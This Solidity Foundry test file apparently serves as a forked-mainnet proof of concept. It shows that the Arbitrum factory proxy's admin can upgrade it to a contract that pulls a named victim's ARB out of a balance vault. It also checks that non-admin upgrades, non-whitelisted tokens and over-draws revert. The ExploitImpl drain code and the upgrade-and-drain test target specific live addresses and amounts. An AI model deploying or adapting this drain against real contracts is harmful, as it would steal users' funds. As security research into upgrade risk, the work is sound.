// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
}
interface IERC20 {
    function balanceOf(address) external view returns(uint256);
    function transfer(address,uint256) external returns(bool);
}
interface IBalanceVaultV3 {
    function transferBalanceFromVault(address _account, address _token, uint256 _amount) external;
    function balances(address _token, address _account) external view returns (uint256);
    function userApproveFactories(address _account, address _factory) external view returns (bool);
    function whiteFactories(address _factory, address _token) external view returns (bool);
}
interface ITransparentProxy {
    function upgradeToAndCall(address newImplementation, bytes calldata data) external payable;
}
interface ILendingPoolV3 {
    function getCash() external view returns (uint256);
    function totalBorrows() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function whitelist(address) external view returns (bool);
}

contract ExploitImpl {
    function drain(address vault, address token, address victim, uint256 amount, address to) external {
        IBalanceVaultV3(vault).transferBalanceFromVault(victim, token, amount);
        uint256 bal = IERC20(token).balanceOf(address(this));
        require(IERC20(token).transfer(to, bal), "transfer failed");
    }
    // negative control impl: tries to sweep USDC.e although factory not whitelisted
    function drainUsdc(address vault, address token, address victim, uint256 amount) external {
        IBalanceVaultV3(vault).transferBalanceFromVault(victim, token, amount);
    }
}

contract DiamondLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FACTORY = 0x247B33BADbB44633522C00772384038816675B3c;
    address constant VAULT   = 0x8610D60f5329B0560c8F0CEb80175F342fe943F3;
    address constant ARB     = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant USDCe   = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant MIRTH   = 0xce12bB556677709Afb58347A9Ad38C8503c8288A;
    address constant ADMIN   = 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;
    address constant VICTIM  = 0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2;
    address constant B3E2    = 0xb3e2cEE3356D2ee5ee28548cA095C6f3093E78aa;
    address constant P65FE   = 0x65fE5785dE94c1a87903C1739b1173C10D9b8F33;
    address constant ATTACKER = address(0xBEEF);

    uint256 constant VICTIM_ARB = 719485966638750346;
    uint256 constant B3E2_USDCE = 519729143;
    bytes32 constant ADMIN_SLOT = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;
    bytes32 constant IMPL_SLOT  = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    event log_named_address(string key, address val);

    function assertEq(uint a,uint b,string memory m) internal pure { if(a!=b) revert(m); }
    function assertGt(uint a,uint b,string memory m) internal pure { if(!(a>b)) revert(m); }
    function assertTrue(bool c,string memory m) internal pure { if(!c) revert(m); }

    function test_state_live_matches() public {
        require(block.chainid == 42161, "wrong chain");
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("evm_block_number_l1_view", block.number);
        emit log_named_uint("victim_vault_arb", IBalanceVaultV3(VAULT).balances(ARB, VICTIM));
        emit log_named_uint("victim_vault_usdce", IBalanceVaultV3(VAULT).balances(USDCe, VICTIM));
        emit log_named_uint("b3e2_vault_usdce", IBalanceVaultV3(VAULT).balances(USDCe, B3E2));
        emit log_named_uint("factory_arb", IERC20(ARB).balanceOf(FACTORY));
        emit log_named_uint("factory_mirth", IERC20(MIRTH).balanceOf(FACTORY));
        emit log_named_uint("pool65fe_cash", ILendingPoolV3(P65FE).getCash());
        emit log_named_uint("pool65fe_borrows", ILendingPoolV3(P65FE).totalBorrows());
        emit log_named_uint("pool65fe_supply", ILendingPoolV3(P65FE).totalSupply());
        assertEq(IBalanceVaultV3(VAULT).balances(ARB, VICTIM), VICTIM_ARB, "victim ARB mismatch");
        assertTrue(IBalanceVaultV3(VAULT).userApproveFactories(VICTIM, FACTORY), "victim approval false");
        assertTrue(IBalanceVaultV3(VAULT).whiteFactories(FACTORY, ARB), "factory not white ARB");
        assertTrue(!IBalanceVaultV3(VAULT).whiteFactories(FACTORY, USDCe), "factory unexpectedly white USDCe");
        assertEq(ILendingPoolV3(P65FE).getCash(), 0, "pool cash nonzero");
    }

    function test_exploit_drains_and_gas() public {
        uint256 g0 = gasleft();
        ExploitImpl impl = new ExploitImpl();
        uint256 deployGas = g0 - gasleft();
        bytes memory data = abi.encodeCall(ExploitImpl.drain, (VAULT, ARB, VICTIM, VICTIM_ARB, ATTACKER));
        uint256 g1 = gasleft();
        vm.prank(ADMIN);
        ITransparentProxy(FACTORY).upgradeToAndCall(address(impl), data);
        uint256 upgradeGas = g1 - gasleft();
        emit log_named_uint("impl_deploy_gas", deployGas);
        emit log_named_uint("upgrade_and_drain_gas", upgradeGas);
        emit log_named_uint("attacker_arb", IERC20(ARB).balanceOf(ATTACKER));
        emit log_named_uint("factory_arb_after", IERC20(ARB).balanceOf(FACTORY));
        emit log_named_uint("victim_vault_arb_after", IBalanceVaultV3(VAULT).balances(ARB, VICTIM));
        assertEq(IERC20(ARB).balanceOf(ATTACKER), VICTIM_ARB, "attacker ARB mismatch");
        assertEq(IBalanceVaultV3(VAULT).balances(ARB, VICTIM), 0, "victim ARB not zero");
        assertEq(IERC20(ARB).balanceOf(FACTORY), 0, "factory ARB not zero");
        // verify remaining max value: USDC.e of B3E2 inaccessible (not white)
        uint256 snap = vm.snapshot();
        ExploitImpl impl2 = new ExploitImpl();
        bytes memory data2 = abi.encodeCall(ExploitImpl.drainUsdc, (VAULT, USDCe, B3E2, B3E2_USDCE));
        vm.prank(ADMIN);
        bool reverted=false; string memory reason="";
        try ITransparentProxy(FACTORY).upgradeToAndCall(address(impl2), data2) {} catch Error(string memory r) { reverted=true; reason=r; } catch { reverted=true; reason="unknown"; }
        emit log_named_string("usdce_drain_reverted", reverted ? "yes":"no");
        emit log_named_string("usdce_drain_reason", reason);
        assertTrue(reverted, "USDC.e drain unexpectedly succeeded");
        vm.revertTo(snap);
    }

    function test_negative_non_admin_upgrade_reverts() public {
        ExploitImpl impl = new ExploitImpl();
        bytes memory data = abi.encodeCall(ExploitImpl.drain, (VAULT, ARB, VICTIM, VICTIM_ARB, ATTACKER));
        vm.prank(ATTACKER);
        bool reverted=false; string memory reason="";
        try ITransparentProxy(FACTORY).upgradeToAndCall(address(impl), data) {} catch Error(string memory r) { reverted=true; reason=r; } catch { reverted=true; reason="no-reason"; }
        emit log_named_string("non_admin_upgrade_reverted", reverted?"yes":"no");
        emit log_named_string("non_admin_reason", reason);
        assertTrue(reverted, "non-admin upgrade succeeded");
    }

    function test_negative_existing_harvest_nothing() public {
        (bool ok, bytes memory ret) = FACTORY.call(abi.encodeWithSelector(bytes4(0x4641257d)));
        emit log_named_string("harvest_call_ok", ok?"yes":"no");
        emit log_named_uint("harvest_revert_return_len", ret.length);
        assertTrue(!ok, "harvest unexpectedly succeeded");
    }

    function test_negative_insufficient_amount_reverts() public {
        uint256 snap = vm.snapshot();
        ExploitImpl impl = new ExploitImpl();
        bytes memory data = abi.encodeCall(ExploitImpl.drain, (VAULT, ARB, VICTIM, VICTIM_ARB+1, ATTACKER));
        vm.prank(ADMIN);
        bool reverted=false; string memory reason="";
        try ITransparentProxy(FACTORY).upgradeToAndCall(address(impl), data) {} catch Error(string memory r) { reverted=true; reason=r; } catch { reverted=true; reason="unknown"; }
        emit log_named_string("overdrain_reverted", reverted?"yes":"no");
        emit log_named_string("overdrain_reason", reason);
        assertTrue(reverted, "overdrain succeeded");
        vm.revertTo(snap);
    }
}
